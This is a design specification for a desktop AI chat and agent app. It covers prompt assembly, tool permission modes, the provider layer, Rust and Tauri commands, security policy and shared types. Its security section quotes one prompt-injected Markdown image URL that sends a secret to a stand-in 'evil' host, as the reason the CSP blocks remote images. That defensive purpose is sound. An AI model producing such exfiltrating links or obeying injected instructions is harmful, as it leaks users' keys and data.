**System prompt order** (each part only if present): agent core prompt (workspace) or tools prompt (chat with tools) → AGENTS.md/CLAUDE.md (workspace, if enabled) → workspace instructions → computer-use prompt → MCP server instructions block → project instructions → project knowledge (whole files if total ≤ 30 % of the model context, else top BM25 chunks for the latest user message within 15 % of context, with `<knowledge file="…">` tags) → memory facts (S, ≤ 2k tokens) → assistant instructions → `<user_system_prompt>` (conversation `systemPrompt`) → plan-mode instruction when `agentMode === "plan"`.

**Tool sets by permission mode**
| Mode | Local tools offered | Approval |
|---|---|---|
| `plan` | read-only tools + `todo_write` + `propose_plan` | local tools: none needed (no writes); outside-workspace reads ask |
| `read-only` | read-only tools + `todo_write` | outside-workspace reads ask |
| `ask` | all | edits, deletes, moves, commands, outside paths, network fetch ask; `commandAllow` prefixes and always-allow skip |
| `auto-edit` | all | commands, deletes outside workspace, outside paths ask |
| `full` | all | none |

**MCP tools** are offered in every mode, except that in `plan` and `read-only` only tools annotated `readOnlyHint: true` are offered. Annotations are self-declared by the server, so they never bypass approval on their own: every MCP call follows the server's policy (`ask` (default) = always ask; `read-free` = `readOnlyHint` tools run without asking, others ask; `all-free` = never ask), and in `plan`/`read-only` the policy `all-free` is treated as `read-free`. `full` mode skips MCP approvals only when the server policy is not `ask`. Computer actions: observe actions (screenshot, cursor position) free; others ask unless `full`.

**Plan mode.** `propose_plan({markdown})` stores `conversation.plan = {status:"pending"}` and ends the turn. The attention bar and Plan pane offer **Approve & run** (switches `agentMode` to the chosen mode — Ask first by default, Auto-edit option — and sends "Approved. Execute the plan." plus any line comments) or **Revise** (keeps plan mode, sends the user's feedback).

**Checkpoints & rewind.** A turn's checkpoint is the ordered list of its file-changing tool messages (`write_file`, `edit_file`, `delete_path`, `move_path`). "Rewind to here" on message M: *Restore code* undoes, in reverse order, every non-undone change in turns at or after M's turn; *Restore conversation* sets `currentLeafId` to M's parent (M and later stay as a branch); *Both* does both. Failures are listed in a toast with "Show details".

**Undo** keeps v0.3 Rust commands (`undo_write`, `restore_backup`, `undo_move`); `previousRef` blobs are decompressed and passed as `previous`.

**Subagents (S).** `task({description, prompt, tools: "read-only"|"inherit", model?})` runs a nested `runTurn` with fresh history in a hidden child conversation (`incognito`-like, not listed), streams a collapsible card, returns the final text. Depth 1, max 3 parallel, cost added to parent.

**Events.** `on(listener)` receives every `EngineEvent` (§4.3). The engine also updates `runStore` so most UI never needs events. Remote (P16) and desktop (P07) consume events. `files:changed` carries `convId` and `turnId` (the inspector auto-switch and the Changes pane key on them).

**Commands from other surfaces.** Slash commands run through `runCommand(id, arg, {activeConvId: convId, source})` (§4.6.2), so `/compact` from the phone acts on the phone's conversation, not the desktop's active one; `runCommand` enforces `remoteSafe` when `source === "remote"`.

**Remote clamps.** Whatever the source of defaults (assistant, project, workspace, settings), a conversation created or driven by a remote device without `allowEscalation` is clamped **after** defaults are resolved: `agentMode` `full` → `ask`, `tools.computer` → false. P16 applies this in `chat.new`, before the first `chat.send` of a conversation and in `plan.decide` (`approve-auto` → `ask` when not allowed).

### 3.5 Provider layer

Normative design: providers.md §0–§11, with these v1 decisions:

1. **Phases in this pass:** P03 delivers providers.md phases P1 + P2 (transport, keys, registry, canonical, catalog, pricing, openai-chat dialect, all defs) and P5 items `utilityModel` and cost estimation. P17 delivers phase P3 (Anthropic native, M) and phase P4 (Responses, Gemini native, S).
2. **Dialect registration**: `registry.ts` exposes `registerDialect(dialect, loader)`. P03 registers `openai-chat`. P99 bootstrap registers P17's adapters. A def whose dialect isn't registered falls back to its next listed dialect; if none, `runModel` throws `ProviderError("Dialect not available", null, "invalid_request", false, null)`.
3. **Defs shipped** (`providers/defs/*.ts`): openrouter, openai (dialects `["openai-responses","openai-chat"]`; until P17 lands it falls back to chat), anthropic (`["anthropic"]`), google (`["openai-chat","gemini"]` compat first), xai (`["openai-responses","openai-chat"]`), groq, deepseek, mistral, together, fireworks, cerebras, ollama, lmstudio, custom-openai, custom-anthropic.
4. **HTTP**: all model, catalog and account requests go through `transport.ts` → Rust `net_*` (§3.7). The webview never calls provider URLs (`connect-src` forbids it).
5. **Keys**: `keys.ts` → `secret_*`; `migrateLegacyKey()` moves v0.3 `apiKey` on first run. `providerHasKey(id)` returns `null` until the first `secret_status` round trip has finished (then `true`/`false`), so the UI can avoid flashing the no-key card; `catalogStore.ready` turns true only after key status and cached catalogs are loaded.
6. **Settings ▸ Providers card data**: `ProviderConfig` + `secret_status` (hint, `backend`) + `account()` + catalog status count/error. Badges: **"Not protected"** (warn) when `backend === "file"` (key stored in a plaintext file because Credential Manager failed); **"Unencrypted"** (warn) when the base URL is `http:` and the host is not loopback (`localhost`, `127.0.0.0/8`, `::1`). Actions: set key (validates by `account()` or `listModels()`), remove key, refresh models, edit advanced (base URL change → `providers.rebindKey(id, newOrigin)`, which calls `secret_rebind`; Rust shows a **native confirm dialog** naming the new origin before moving the key, §3.10). **Settings reactivity**: P03 subscribes through `deps.subscribeSettings` and, when `settings.providers` changes (added/removed/enabled/baseUrl/dialect/headers/manualModels), reloads only the affected providers' catalogs and statuses.
7. **Curated onboarding models** (`providers/curated.ts`): resolve by first match in catalog order of preference lists, e.g. Smartest: `["anthropic/claude-opus-4.5","openai/gpt-5","google/gemini-2.5-pro"]` with fallbacks by caps (highest price tools+reasoning model); Fast & cheap: cheapest tools-capable with context ≥ 128k; Coding: preference list then tools + reasoning; Vision: `caps.input` includes image; Free: `ModelInfo.free === true`; Local: first local model. Lists live in code and are easy to update.
8. **Catalog** (providers.md §8): SWR cache in `kv` (`catalog:<providerId>`), TTL 6 h cloud / 20 s local, refresh on picker open for local. `catalogStore` holds the merged state. OpenRouter endpoints (`endpoints(ref)`) are cached per model in `catalogStore.endpoints`.
9. **Params**: `params/schema.ts` = port of `params.ts` PARAMS with `scope`, `canonical` and `tier` (`"basic"|"advanced"`) added, new groups (Anthropic, Google, Local, Groq), and the `plugin.web*` specs re-scoped: `plugin.web` is no longer user-facing (driven by `tools.web`); engine/search options stay advanced. `collectParams` (canonical.ts) maps `ParamState` + `ChatTools.web` → `CanonicalParams` + passthrough + dropped.
10. **Cost**: `estimateCost` when the provider doesn't report cost (`costEstimated: true`, UI shows "~$"). Local providers: $0.

### 3.6 Rendering pipeline (P10)

Normative: performance.md §3.2 (stream store, rAF), §4 (block-memoized Markdown), §5 (virtualization), §6.2–6.3 (lazy highlight and KaTeX). Decisions:
- Virtualization uses P02's in-house `VirtualList` (dynamic heights via one shared `ResizeObserver`, prefix sums, anchoring on height change above viewport, stick-to-bottom, `scrollToIndex`). No `virtua`/`react-virtuoso` dependency.
- Markdown: `react-markdown` + `remark-gfm` + `remark-math` for parse; custom `code` component using `lowlight` with languages loaded on demand via `import.meta.glob("/node_modules/highlight.js/es/languages/*.js")`; `rehype-katex` and `katex.min.css` loaded by dynamic `import()` on the first block containing math. `rehype-highlight` is not used. **Unlabelled fences** (v0.3 auto-detected them): after the block closes, an idle callback runs `lowlight.highlightAuto` restricted to a fixed list of common grammars (typescript, javascript, json, python, bash, powershell, rust, go, java, cpp, csharp, xml/html, css, sql, yaml; lives in `chat/markdown/autodetect.ts`; loaded lazily together on the first unlabelled fence), with results cached by content hash. Never on the streaming tail.
- Images in Markdown: `https:` images are click-to-load placeholders (§2.4); `data:`/`blob:`/`rcblob:` render directly. Mermaid always runs with `securityLevel: "strict"`, `htmlLabels: false`.
- Streaming tail: plain text inside an unclosed fence; otherwise gfm-only parse; no math/highlight until the block closes.
- Parsed block cache: module LRU of 300 elements keyed by `msgId:blockStart:hash`.
- Tool argument streaming shows "writing 12.4 KB…" (no partial JSON parse per frame).
- Diff hunks come from `toolMeta.hunks`; `lineDiff` only runs when expanding a legacy row without hunks.
- `.ch-msg { content-visibility: auto; contain-intrinsic-size: auto 320px }` in addition to windowing; fade-in only on messages created after mount.

### 3.7 Rust modules

| Module | Owner | Role | Public surface for P99 |
|---|---|---|---|
| `tools.rs` (+ `tools/file_index.rs`) | P05 | file tools; all FS work in `spawn_blocking`; cached file index for `list_files_json`, invalidated by write tools and a 30 s TTL | commands (§3.8) |
| `procs.rs` | P05 | commands, background processes, `fetch_url`; Windows Job Object per spawned process tree **without** `KILL_ON_JOB_CLOSE` (with `JOB_OBJECT_LIMIT_BREAKAWAY_OK`): Stop = `TerminateJobObject`; normal completion just closes the handle, so processes the command deliberately detached (`Start-Process`, `start http://…`, `code .`) survive; `kill_command` non-blocking | commands; `procs::shutdown()` (terminates jobs of still-running **background** commands; P99 calls it on `RunEvent::Exit`) |
| `docs.rs` | P05 | PDF/Office/Excel extraction (unchanged API) | — |
| `computer.rs` | P05 | screenshots JPEG q80 (PNG for `zoom`), SendInput; heavy work in `spawn_blocking` | commands |
| `mcp.rs` | P04 | MCP client; **fix**: buffer bytes and decode only complete lines (UTF-8 split bug) | commands |
| `net/` | P04 | `net_stream`/`net_fetch`/`net_cancel`/`net_probe` (providers.md §6, with the binary-body delta in §4.8), `Framer`, shared `reqwest::Client` (`net::client()`, used only by `net` in v1; `procs::fetch_url` and `mcp.rs` keep their own clients), secrets in Credential Manager (providers.md §7) with origin-bound injection | commands; `net::secrets::init(config_dir: PathBuf)`; global state is static (no `manage`) |
| `workspace/` | P05 | git (CLI via `std::process::Command`, `CREATE_NO_WINDOW`), PTY (portable-pty/ConPTY), file preview, discarded-file backups | commands; `workspace::init(app_data_dir: PathBuf)` (sets the backup root `<app data>\discarded`; before init, `%TEMP%\RouterChat\discarded`) |
| `remote/` | P06 | LAN server per remote-control.md §3–§4 (module root is `remote/mod.rs`; helper file `net.rs` renamed `netif.rs`) | commands; `remote::init(app: &tauri::AppHandle)` (returns `()`; errors are logged and reported through `remote:status`), `remote::shutdown_blocking()` |
| `desktop/` | P07 | tray, close/quit lifecycle, quick window, global shortcut, notifications, taskbar attention, updater, autostart, `rcart` artifact protocol, temp files, backups | commands; signatures below |

Exact P99-facing signatures (all on the default `tauri::Wry` runtime; pure logic is split into plain functions so harness tests don't need a runtime):
```rust
// desktop (P07)
pub fn setup(app: &mut tauri::App) -> Result<(), Box<dyn std::error::Error>>;
pub fn on_window_event(window: &tauri::Window, event: &tauri::WindowEvent);
pub fn on_second_instance(app: &tauri::AppHandle, args: Vec<String>, cwd: String);
pub fn artifact_protocol(ctx: tauri::UriSchemeContext<'_, tauri::Wry>, request: tauri::http::Request<Vec<u8>>, responder: tauri::UriSchemeResponder);
// remote (P06)
pub fn init(app: &tauri::AppHandle);
pub fn shutdown_blocking();
// net (P04) / workspace (P05) / procs (P05)
pub fn init(config_dir: std::path::PathBuf);          // net::secrets::init
pub fn init(app_data_dir: std::path::PathBuf);        // workspace::init
pub fn shutdown();                                     // procs::shutdown
```
P99 wires them as `.register_asynchronous_uri_scheme_protocol("rcart", desktop::artifact_protocol)`, `.setup(|app| { desktop::setup(app)?; remote::init(app.handle()); net::secrets::init(app.path().app_config_dir()?); workspace::init(app.path().app_data_dir()?); Ok(()) })`, `.on_window_event(desktop::on_window_event)`, and in `run(|_, e| if let RunEvent::Exit = e { procs::shutdown(); remote::shutdown_blocking(); })`.

Rules: no command does filesystem, process, network-blocking or CPU-heavy work on the main thread or directly on a tokio worker (performance.md §7.1). Sync commands are only allowed for O(1) in-memory operations: `remote_emit`, `remote_reply`, `remote_bridge_ready`, `remote_status`, `remote_close_pairing`, `remote_devices`, `remote_audit`, `net_cancel`, `pty_write`, `artifact_put`, `artifact_drop`, `desktop_set_close_to_tray`. **This rule overrides remote-control.md §4.3**: `remote_update_config`, `remote_interfaces`, `remote_open_pairing` (renders the QR), `remote_confirm_device`, `remote_set_device`, `remote_revoke`, `remote_revoke_all` (write the device file / restart listeners) are `async` with blocking work in `spawn_blocking`; names, arguments and return types are unchanged (JS already awaits every `invoke`).

### 3.8 Tauri commands (complete list)

JS calls use camelCase argument names (Tauri default). All return `Result<T, String>` unless noted; `call<T>()` in `src/core/tauri.ts` rejects with the string. Typed TS wrappers for every new command (and the TS mirrors of their Rust types) live in P01's `src/core/rust.ts` (§4.8), so no wave-2 package declares Rust shapes itself. **ACL**: every command below is listed in the app manifest (`build.rs`, §6.4) and granted only to the `main` window; the `quick` window gets no app commands.

**Existing — names, arguments and JSON shapes unchanged** (P05 makes the sync ones async and moves blocking work to `spawn_blocking`; JS call sites do not change):
`resolve_path(root, path)`, `env_info()`, `list_dir_entries(root, path)`, `list_files_json(root, query, limit?)`, `list_directory(root, path?, depth?, allowOutside?)`, `read_file(root, path, offset?, limit?, allowOutside?, pages?, maxChars?)`, `view_image(root, path, allowOutside?)`, `file_info(root, path, allowOutside?)`, `find_files(root, pattern, path?, allowOutside?)`, `search_text(root, pattern, path?, globFilter?, caseSensitive?, maxResults?, context?, allowOutside?)`, `write_file(root, path, content, allowOutside?)`, `edit_file(root, path, edits: {old_string,new_string,replace_all}[], allowOutside?)`, `delete_path(root, path, allowOutside?)`, `move_path(root, from, to, allowOutside?)`, `make_directory(root, path, allowOutside?)`, `undo_write(path, previous?)`, `restore_backup(backup, path)`, `undo_move(from, to)`, `project_instructions(root)`, `run_command(root, command, cwd?, timeoutSeconds?, background?, id, allowOutside?)`, `command_output(id, all?)`, `kill_command(id)`, `list_processes()`, `fetch_url(url, maxChars?, raw?)`, `mcp_connect(name, config)`, `mcp_list_tools(name)`, `mcp_call(name, tool, arguments?, timeoutSeconds?)`, `mcp_disconnect(name)`, `mcp_status()`, `mcp_logs(name)`, `computer_info(maxWidth?, maxHeight?)`, `computer_screenshot(display?, maxWidth?, maxHeight?, region?)`, `computer_action(args)`.
Change: `computer_screenshot` and screenshot-returning `computer_action`s return `image/jpeg` data URLs (zoom stays PNG). Change: `list_files_json` is index-backed.

**New — P05 (workspace)**
| Command | Rust signature | Returns (TS) |
|---|---|---|
| `file_index_invalidate` | `async fn file_index_invalidate(root: String) -> Result<(), String>` | `void` |
| `paths_exist` | `async fn paths_exist(paths: Vec<String>) -> Vec<bool>` (absolute paths; directory or file; never errors; 2 s timeout per path for offline network/OneDrive drives → `false`) | `boolean[]` |
| `preflight_paths` | `async fn preflight_paths(root: String, paths: Vec<String>) -> Result<Vec<Resolved>, String>` | `Resolved[]` (same shape as `resolve_path`) |
| `file_preview` | `async fn file_preview(root: String, path: String, max_bytes: Option<u64>, pages: Option<String>) -> Result<FilePreview, String>` | `FilePreview` |
| `git_status` | `async fn git_status(root: String) -> Result<GitStatus, String>` | `GitStatus` |
| `git_diff` | `async fn git_diff(root: String, path: Option<String>, staged: bool, context: Option<u32>) -> Result<GitDiff, String>` | `GitDiff` |
| `git_stage` / `git_unstage` | `async fn git_stage(root: String, paths: Vec<String>) -> Result<(), String>` | `void` |
| `git_discard` | `async fn git_discard(root: String, paths: Vec<String>) -> Result<DiscardResult, String>` (tracked: `git restore --worktree --staged`; untracked: moved to `<app data>\discarded\<yyyyMMdd-HHmmss>\<relative path>`, the single backup location; backups older than 14 days are pruned on `workspace::init`) | `DiscardResult` |
| `git_restore_discarded` | `async fn git_restore_discarded(root: String, backup_dir: String) -> Result<Vec<String>, String>` (moves files back; refuses to overwrite existing files and lists them as conflicts in the error) | `string[]` (restored paths) |
| `git_commit` | `async fn git_commit(root: String, message: String) -> Result<GitCommitResult, String>` | `GitCommitResult` |
| `git_log` | `async fn git_log(root: String, limit: Option<u32>) -> Result<Vec<GitCommit>, String>` | `GitCommit[]` |
| `git_show` | `async fn git_show(root: String, path: String, rev: String) -> Result<Option<String>, String>` | `string \| null` |
| `pty_open` | `async fn pty_open(root: String, cwd: Option<String>, shell: Option<String>, cols: u16, rows: u16, on_event: Channel<PtyEvent>) -> Result<u32, String>` | `number` (pty id) |
| `pty_write` | `fn pty_write(id: u32, data: String) -> Result<(), String>` | `void` |
| `pty_resize` | `async fn pty_resize(id: u32, cols: u16, rows: u16) -> Result<(), String>` | `void` |
| `pty_kill` | `async fn pty_kill(id: u32) -> Result<(), String>` | `void` |
| `pty_list` | `async fn pty_list() -> Vec<PtyInfo>` | `PtyInfo[]` |

**New — P04 (net, secrets)**: `net_stream(req: NetRequest, onEvent: Channel<NetEvent>) -> ()` (resolves after the terminal event), `net_fetch(req: NetRequest) -> NetResponse`, `net_cancel(id: u64) -> bool` (sync), `net_probe(urls: Vec<String>) -> Vec<bool>`, `secret_set(providerId, origin, key) -> SecretStatus`, `secret_delete(providerId) -> ()`, `secret_status(providerIds: Vec<String>) -> Vec<SecretStatus>`, `secret_rebind(app: AppHandle, providerId, origin) -> SecretStatus` (shows a native blocking confirm dialog via `tauri_plugin_dialog::DialogExt` — "Send your {provider} key to {origin}?" — inside `spawn_blocking`; declining returns `Err("cancelled")`; the dialog is skipped only when the new origin equals the stored one). Exact types in §4.8.

**New — P06 (remote)**: remote-control.md §4.3 (`remote_start`, `remote_stop`, `remote_status`, `remote_update_config`, `remote_interfaces`, `remote_open_pairing`, `remote_close_pairing`, `remote_confirm_device`, `remote_devices`, `remote_set_device`, `remote_revoke`, `remote_revoke_all`, `remote_audit`, `remote_bridge_ready`, `remote_reply`, `remote_emit`) with the sync/async split of §3.7, plus `remote_confirm_reconnect(device_id: String, allow: bool) -> Result<(), String>` (async; answers the new-IP re-confirmation, §4.9).

**New — P07 (desktop)**
| Command | Rust signature | Notes |
|---|---|---|
| `desktop_notify` | `async fn desktop_notify(app: AppHandle, title: String, body: String) -> Result<(), String>` | tauri-plugin-notification |
| `desktop_set_attention` | `async fn desktop_set_attention(app: AppHandle, count: u32, flash: bool) -> Result<(), String>` | overlay icon when count > 0 (`set_overlay_icon`), tray tooltip, `request_user_attention(Informational)` when `flash` |
| `desktop_set_close_to_tray` | `fn desktop_set_close_to_tray(enabled: bool)` | atomic flag read by `on_window_event` |
| `desktop_quit` | `async fn desktop_quit(app: AppHandle) -> Result<(), String>` | `app.exit(0)` (closes every window incl. the hidden `quick`, runs `RunEvent::Exit` hooks). Called by JS after it has flushed (§3.12) |
| `desktop_set_tray_state` | `fn desktop_set_tray_state(remote_enabled: bool)` | updates the tray item label "Remote control: On/Off" (sync; in-memory + menu item `set_text`) |
| `backup_write` | `async fn backup_write(app: AppHandle, name: String, content: String) -> Result<String, String>` | writes `<app data>\backups\<sanitized name>` (creates the folder), returns the absolute path |
| `desktop_set_quick_hotkey` | `async fn desktop_set_quick_hotkey(app: AppHandle, accelerator: Option<String>) -> Result<(), String>` | unregisters the old one; error text on conflict |
| `desktop_show_main` | `async fn desktop_show_main(app: AppHandle) -> Result<(), String>` | show, unminimize, focus |
| `desktop_toggle_quick` | `async fn desktop_toggle_quick(app: AppHandle, show: Option<bool>) -> Result<(), String>` | creates the `quick` window lazily |
| `desktop_set_autostart` | `async fn desktop_set_autostart(app: AppHandle, enabled: bool) -> Result<(), String>` | S |
| `desktop_check_update` | `async fn desktop_check_update(app: AppHandle) -> Result<Option<UpdateInfo>, String>` | "not configured" error when pubkey is a placeholder |
| `desktop_install_update` | `async fn desktop_install_update(app: AppHandle) -> Result<(), String>` | download + install + restart. JS always calls `flushPersistence()` and the before-quit hooks first (§3.12) |
| `app_info` | `async fn app_info(app: AppHandle) -> Result<AppInfo, String>` | version, dirs |
| `open_data_dir` | `async fn open_data_dir(app: AppHandle) -> Result<(), String>` | opens app data dir in Explorer |
| `desktop_write_temp` | `async fn desktop_write_temp(name: String, content: String) -> Result<String, String>` | writes `%TEMP%\RouterChat\<sanitized name>`, returns path (for "Open in browser") |
| `artifact_put` | `fn artifact_put(id: String, version: u32, content: String, mime: String) -> String` | stores in memory map (≤ 64 entries LRU, ≤ 8 MB each); returns `http://rcart.localhost/<id>/<version>` |
| `artifact_drop` | `fn artifact_drop(id: String)` | |

### 3.9 Tauri events

| Event | Direction | Payload | Emitter → listener |
|---|---|---|---|
| `remote:request`, `remote:subscriptions`, `remote:status`, `remote:pair-request`, `remote:audit` | Rust → main | remote-control.md §4.3 | P06 → P16 |
| `remote:reconnect-request` | Rust → main | `{ deviceId: string; deviceName: string; oldIp: string; newIp: string }` (§4.9) | P06 → P16 (dialog → `remote_confirm_reconnect`) |
| `tray:action` | Rust → main | `{ action: "new-chat" \| "quick-ask" \| "show" \| "remote-toggle" \| "quit-requested" }` | P07 Rust → P07 TS |
| `app:close-requested` | Rust → main | `{}` (main window close with close-to-tray off; Rust has called `api.prevent_close()`) | P07 Rust → P07 TS (flush, then `desktop_quit`) |
| `app:second-instance` | Rust → main | `{ args: string[]; cwd: string }` | P07 Rust → P07 TS (focus main; future deep links) |
| `update:available` | Rust → main | `UpdateInfo` | P07 Rust (startup check if enabled) → P07 TS (`setUpdateAvailable(info)` → sidebar update banner) |
| `quick:ask` | quick → main | `{ text: string; model?: ModelRef }` | P07 quick UI → P07 main bridge |
| `quick:delta` | main → quick | `{ convId: string; content: string }` (full text so far; emitted from `engine().on("delta")` for that conversation, coalesced through the streamStore flush (§3.2), never rAF-bound) | P07 |
| `quick:done` | main → quick | `{ convId: string; error?: string }` | P07 |
| `quick:open` | quick → main | `{ convId: string }` | P07 |
| `quick:hello` | quick → main | `{}` (quick window mounted; main replies with `quick:state {model, models: ModelRef[]}`) | P07 |

### 3.10 Security

- **CSP** (`tauri.conf.json`, P99):
  `default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob:; font-src 'self' data:; connect-src 'self' ipc: http://ipc.localhost data: blob:; frame-src http://rcart.localhost rcart:; worker-src 'self' blob:; media-src 'self' data: blob:; object-src 'none'; base-uri 'none'; form-action 'none'`.
  - No `https:` in `img-src`: prompt-injected Markdown like `![](https://evil/?d=<secret>)` must not exfiltrate on render. Remote images are click-to-load through `net_fetch` (§2.4).
  - `data: blob:` in `connect-src` so `fetch(dataUrl)` / `fetch(blobUrl)` work in production exactly as in tests.
  - `script-src` is **never** relaxed (no `'unsafe-eval'`/`'unsafe-inline'`). Mermaid runs with `securityLevel:"strict"`; if it can't run under this CSP, P10 renders Mermaid inside the `rcart` sandbox instead and P99 records it.
  - `devCsp` (dev only) additionally allows `http://localhost:1420 ws://localhost:1420` in `connect-src` and `'unsafe-inline'` + `http://localhost:1420` in `script-src` (Vite HMR and the React-refresh preamble). P99's first step is writing `tauri.conf.json` and confirming `npm run tauri dev` starts and hot-reloads under it.
- **Keys** never in localStorage, exports, settings JSON, logs or the remote protocol. Origin-bound injection in Rust (providers.md §6.5). Moving a key to a new origin (`secret_rebind`) always passes a **native** confirm dialog in Rust that names the origin, so script in the webview can't silently redirect a key. When Credential Manager is unavailable the plaintext fallback is never silent: provider cards show "Not protected" (§3.5 item 6). MCP `env`/`headers` remain in settings (documented as plaintext in Settings ▸ Connectors help), are redacted in exports and are never sent to remote clients.
- **Artifacts** only in the `rcart` origin sandbox (§2.9), with the IPC-isolation test in §7.3. Model-generated HTML is never injected into the main document.
- **Markdown** in the main app: `react-markdown` without raw HTML (`skipHtml` / no `rehype-raw`); links open externally via opener with `http/https/mailto` only.
- **Command ACL**: `build.rs` declares every app command in `tauri_build::AppManifest::commands`, so each needs an explicit permission; `capabilities/default.json` (window `main`) grants the permission set `app-main` (all app commands, defined in `src-tauri/permissions/app-main.toml`); `capabilities/quick.json` grants none (the quick window only emits/listens to events and uses `core:window` hide/drag). P99 verifies that `invoke("write_file")` from the quick window fails.
- **Capabilities**: main window as today + window controls for the custom title bar; quick window minimal (§6.4).
- **Remote**: remote-control.md §6 in full, plus: re-confirmation when a device's session cookie is presented from a different IP than its last one (§4.9); default `idleExpiryDays` 7; clamps after defaults (§3.4).

### 3.11 Performance budgets (acceptance targets for P99; owners in brackets)

performance.md §10 table is normative. Key gates: entry JS ≤ 350 KB min / ≤ 110 KB gzip [P00 records the legacy baseline; every package reports its entry-reachable size in its hand-off; the mandatory lazy list is §0.1 rule 12; P99 gates via `check:bundle`]. The entry is expected to hold React + react-dom (~140 KB min / 45 KB gzip), react-markdown/remark-gfm/micromark (~90 KB / 28 KB), lowlight core, and shell/chat/composer/state/providers/engine/ui code; if the measured total after all lazy splits still exceeds the gate, P99 moves `react-markdown` behind the first-message boundary (the empty state needs no Markdown) before considering any budget change, and any change is recorded in §8; cold start ≤ 800 ms p50 independent of history [P01, P99]; chat switch to 1,000 messages ≤ 150 ms first paint [P01, P10]; scrolling 60 fps with ≤ 3,000 list DOM nodes [P10, P02]; streaming ≤ 6 ms main thread per frame, no long task > 50 ms [P08, P10]; typing p95 ≤ 16 ms idle / ≤ 24 ms streaming [P11]; no Tauri command blocks the main thread > 2 ms [P05, P04, P06, P07]; @mention suggestions ≤ 30 ms after index build [P05, P11]; storage per computer-use action ≤ 250 KB [P05, P01]. A dev-only perf HUD (`localStorage.rcPerf = "1"`) and a fixture generator (`/perf-seed <n>` in dev builds) are delivered by P10 and P01 respectively (§5).

### 3.12 Window lifecycle: close, quit, update (P07 owns, P99 wires)

- **No JS `onCloseRequested` handler anywhere.** Rust decides in `desktop::on_window_event` for `WindowEvent::CloseRequested` on `main`: if close-to-tray is on → `api.prevent_close()` + `window.hide()`; else → `api.prevent_close()` + emit `app:close-requested` to main + start a 5 s fallback timer that calls `app.exit(0)` if JS never answers.
- **Quit path (JS, P07)**: on `app:close-requested` or tray `quit-requested`: `await runBeforeQuitHooks()` (P01 registry, §4.2; the engine records interrupted background commands, the remote bridge closes) → `await flushPersistence()` → `call("desktop_quit")` (`app.exit(0)`, which also closes the hidden `quick` window so the process really exits). `RunEvent::Exit` then runs `procs::shutdown()` and `remote::shutdown_blocking()`.
- **Update path**: the "Restart to update" action runs the same hooks and flush, then `desktop_install_update` (the NSIS installer exits the process without further callbacks).
- **Hidden-window flushing**: `visibilitychange → hidden` and `pagehide` trigger `flushPersistence()` (P01 registers these listeners itself in `bootstrapState`).
- The quick window hides on blur/Esc via `getCurrentWindow().hide()` (allowed by `quick.json`), never through an app command.

---

## 4. Shared contracts

### 4.1 `src/core/types.ts` (verbatim; written by P00; frozen)

```ts
// RouterChat v1 shared data types. FROZEN CONTRACT: change only through docs/SPEC.md (P99).

/* ───────────────────────── identifiers */
/** Lowercase slug [a-z0-9-]{1,32}; never contains "/" or ":". */
export type ProviderId = string;
/** "<providerId>:<modelId>", split on the FIRST colon (model ids may contain ":"). */
export type ModelRef = string;
/** "rcblob:<sha256 hex>" pointing into the IndexedDB blobs store. */
export type BlobRef = string;
export type ConvMode = "chat" | "workspace";
export type Role = "system" | "user" | "assistant" | "tool";
export type AgentMode = "plan" | "read-only" | "ask" | "auto-edit" | "full";
export type Decision = "once" | "always" | "deny";
export type ToolStatus = "running" | "ok" | "error" | "denied" | "cancelled";
/** Ollama and LM Studio use "openai-chat" (their OpenAI-compatible endpoints); there is no native Ollama dialect in v1. */
export type Dialect = "openai-chat" | "openai-responses" | "anthropic" | "gemini";
export type ProviderKind =
  | "openrouter" | "openai" | "anthropic" | "google" | "xai" | "groq" | "deepseek" | "mistral"
  | "together" | "fireworks" | "cerebras" | "ollama" | "lmstudio"
  | "openai-compatible" | "anthropic-compatible";

/* ───────────────────────── message parts */
export interface Attachment {
  id: string;
  kind: "image" | "pdf" | "audio" | "text";
  name: string;
  mime: string;
  /** BlobRef once persisted; a data: URL only transiently before ingest. */
  dataUrl?: string;
  /** decoded text for text-like files */
  text?: string;
  size: number;
  /** 320px JPEG thumbnail for images over 300 KB */
  thumbRef?: BlobRef;
  /** workspace-relative path when attached via @mention or the Files pane */
  path?: string;
}

export interface ToolCall {
  id: string;
  type: "function";
  function: { name: string; arguments: string };
  /** opaque provider data that must round-trip (e.g. Gemini thought signatures) */
  extra?: Record<string, unknown>;
}

export type ReasoningFormat =
  | "anthropic-claude-v1" | "openai-responses-v1" | "google-gemini-v1" | "xai-responses-v1"
  | "deepseek-reasoning-content" | "openrouter" | "unknown";

export type ReasoningDetail =
  | { type: "reasoning.text"; text: string; signature?: string; format: ReasoningFormat; index?: number; id?: string }
  | { type: "reasoning.summary"; summary: string; format: ReasoningFormat; index?: number; id?: string }
  | { type: "reasoning.encrypted"; data: string; format: ReasoningFormat; index?: number; id?: string };

export interface Annotation {
  type: string;
  url_citation?: { url: string; title?: string; content?: string; start_index?: number; end_index?: number };
  [k: string]: unknown;
}

export interface TokenLogprob {
  token: string;
  logprob: number;
  top_logprobs?: { token: string; logprob: number }[];
}

export interface MessageStats {
  /** provider-native model id that answered */
  model?: string;
  /** ref that was requested */
  ref?: ModelRef;
  /** upstream provider name (OpenRouter routing) or provider label */
  provider?: string;
  providerId?: ProviderId;
  dialect?: Dialect;
  promptTokens?: number;
  completionTokens?: number;
  reasoningTokens?: number;
  cachedTokens?: number;
  cacheWriteTokens?: number;
  cost?: number;
  /** true when computed from catalog pricing (shown as "~$") */
  costEstimated?: boolean;
  durationMs?: number;
  ttftMs?: number;
  finishReason?: string;
  nativeFinishReason?: string;
  generationId?: string;
  rateLimit?: { remainingRequests?: number; remainingTokens?: number; resetAt?: number };
}

export interface DiffLine {
  type: "ctx" | "add" | "del" | "gap";
  text: string;
  a?: number;
  b?: number;
}

export interface ToolMeta {
  path?: string;
  from?: string;
  to?: string;
  created?: boolean;
  backup?: string;
  /** gzip text snapshot before the change; null = the file did not exist */
  previousRef?: BlobRef | null;
  afterRef?: BlobRef;
  /** precomputed display diff, at most 600 lines */
  hunks?: DiffLine[];
  added?: number;
  removed?: number;
  command?: string;
  exitCode?: number | null;
  background?: boolean;
  [k: string]: unknown;
}

export interface MessageVia {
  deviceId: string;
  deviceName: string;
}

export interface ChatMessage {
  id: string;
  convId: string;
  /** previous message on the path; null for a root */
  parentId: string | null;
  /** insertion order within the conversation (monotonic) */
  seq: number;
  role: Role;
  content: string;
  createdAt: number;
  /** all messages produced by one engine turn share this id (the user message's id) */
  turnId?: string;
  reasoning?: string;
  reasoningDetails?: ReasoningDetail[];
  attachments?: Attachment[];
  /** generated images: BlobRef or https URL */
  images?: string[];
  toolCalls?: ToolCall[];
  toolCallId?: string;
